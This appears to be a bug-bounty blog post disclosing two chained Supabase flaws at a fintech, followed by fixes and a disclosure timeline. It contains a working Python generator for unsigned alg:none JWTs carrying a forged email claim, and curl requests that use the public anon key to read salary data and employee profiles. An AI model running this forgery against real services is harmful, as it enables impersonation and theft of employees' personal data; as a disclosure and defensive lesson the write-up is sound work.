---
layout: post
title: "Chaining Supabase Misconfigurations: JWT Bypass + RLS Leak at a European Fintech"
date: 2026-08-20
tags: [supabase, jwt, rls, fintech, bug-bounty]
description: "How two Supabase misconfigurations created a chain attack exposing salary data and enabling CEO impersonation at Payhawk."
---

Two misconfigurations in separate Supabase projects created a chain attack:
1. **Missing JWT signature verification** in Edge Functions allowed forging tokens as any employee
2. **Missing Row-Level Security** exposed 427 employee records including corporate emails

Combined: unauthenticated attacker → employee directory → CEO impersonation → access to salary data, performance reviews, and compensation decisions.

| Finding | CVSS 3.1 | Impact |
|---------|----------|--------|
| JWT `alg:none` bypass | 9.1 Critical | Full account takeover via email claim |
| PostgREST RLS absent | 7.5 High | Complete employee directory leak |

---

## Background

Payhawk is a Bulgarian fintech offering corporate cards and expense management, valued at $1B+. During authorized security research under their VDP, I examined their Supabase-based internal tools.

---

## Finding 1: Edge Functions Accept Unsigned JWTs

**Host:** `hawkvibes.payhawk.com` (Supabase project)

### The Vulnerability

Some Edge Functions decoded JWT tokens without verifying signatures. The pattern:

```javascript
// WRONG - just decodes, doesn't verify
const payload = jwtDecode(token);
const userEmail = payload.email;

// CORRECT - verifies signature server-side  
const { data: { user } } = await supabase.auth.getUser(token);
```

### Exploitation

Generate an unsigned token with `alg: none`:

```python
import base64, json, time

def b(o): 
    return base64.urlsafe_b64encode(json.dumps(o).encode()).decode().rstrip('=')

header = {"alg": "none", "typ": "JWT"}
payload = {
    "iss": "https://PROJECT_ID.supabase.co/auth/v1",
    "sub": "00000000-0000-0000-0000-000000000001",
    "aud": "authenticated",
    "role": "authenticated",
    "email": "ceo@target.com",  # Attacker-controlled
    "exp": int(time.time()) + 3600,
    "iat": int(time.time())
}

token = f"{b(header)}.{b(payload)}."  # Empty signature segment
```

The key observation: the third segment is **empty** (`header.payload.`), yet the server accepts it.

### Proof of Concept

```bash
# Using public anon key from their JS bundle (not a secret)
curl "https://PROJECT.supabase.co/functions/v1/private-salary-ranges" \
  -H "apikey: $ANON_KEY" \
  -H "Authorization: Bearer $FORGED_TOKEN"
```

**Result:** HTTP 200, 66KB response containing 278 confidential salary bands.

### Authorization Derives from Attacker-Controlled Claim

Same endpoint, different `email` claim:

| Email in Token | Response |
|----------------|----------|
| `test@payhawk.com` | "Employee record not found" |
| `random@payhawk.com` | "You do not have permission" |
| `ceo@payhawk.com` | "Period 2026-3 is not open for CEO review" |

The CEO's email **passes** authorization — only a business logic check ("period not open") stops the request. When the period opens, full access.

### Data Accessible

| Endpoint | Records |
|----------|---------|
| `private-salary-ranges` | 278 salary bands, €20K–€302K |
| `nominations` | 1,250 compensation decisions |
| `export-employee-scores` | 409 employees, 5 quarters of performance data |
| `fetch-org-given-feedback` | 6,671 peer feedback entries |

---

## Finding 2: PostgREST Tables Readable Without Authentication

**Host:** `okrs.payhawk.com` (separate Supabase project)

### The Vulnerability

Row-Level Security (RLS) was not enabled on employee tables. The public `anon` key (embedded in their frontend JS) granted read access.

### Exploitation

```bash
# Anon key from JS bundle
K2="eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9..."

curl "https://PROJECT.supabase.co/rest/v1/profiles?select=*&limit=1" \
  -H "apikey: $K2" \
  -H "Authorization: Bearer $K2" \
  -H "Prefer: count=exact"
```

**Response header:** `content-range: 0-426/427`

427 employee profiles exposed.

### Exposed Schema

```json
["name", "job_title", "team", "manager", "email", "hibob_id", "updated_at"]
```

| Field | Risk |
|-------|------|
| `email` | Input for Finding 1's JWT forgery |
| `manager` | Complete org hierarchy |
| `hibob_id` | Internal HR system identifier |
| `job_title` | 46 Director+ records for social engineering |

---

## The Chain

```
┌─────────────────────────────────────────────────────────────┐
│  Finding 2: RLS Leak                                        │
│  GET /rest/v1/profiles → 409 corporate emails               │
└─────────────────────────┬───────────────────────────────────┘
                          │
                          ▼
┌─────────────────────────────────────────────────────────────┐
│  Finding 1: JWT Bypass                                      │
│  Forge token with email: ceo@payhawk.com                    │
│  GET /functions/v1/private-salary-ranges → 278 salary bands │
│  GET /functions/v1/nominations → 1,250 comp decisions       │
└─────────────────────────────────────────────────────────────┘
```

An attacker needs **zero prior knowledge** of Payhawk staff. The directory provides everything needed for the impersonation attack.

---

## Root Cause Analysis

| Issue | Cause | Fix |
|-------|-------|-----|
| JWT bypass | `jwtDecode()` instead of `supabase.auth.getUser()` | Set `verify_jwt = true` or use SDK verification |
| RLS absent | Tables created without policies | `ALTER TABLE x ENABLE ROW LEVEL SECURITY;` |
| Anon key exposure | Intended design, but RLS should protect | Not the anon key — the missing RLS is the bug |

---

## Timeline

| Date | Event |
|------|-------|
| 2026-08-04 | Vulnerabilities discovered |
| 2026-08-05 | Report submitted to security@payhawk.com |
| 2026-08-06 | Acknowledgment received [SEC-548] |
| 2026-08-19 | Fix confirmed, bounty offered |

---

## Lessons for Supabase Users

1. **Always use `supabase.auth.getUser()`** — it verifies the JWT server-side
2. **Enable RLS on every table** — even internal tools get exposed
3. **Audit `verify_jwt` settings** on all Edge Functions
4. **Chain thinking** — one leak enables another; fix both

---

## Disclosure

- Coordinated disclosure under Payhawk's VDP
- Published after fix confirmation
- No personal data reproduced; all retrieved data deleted
- Payhawk does not operate a paid bounty but offered a token of appreciation

---

*Thanks to Payhawk Security Team for the professional handling and quick remediation.*
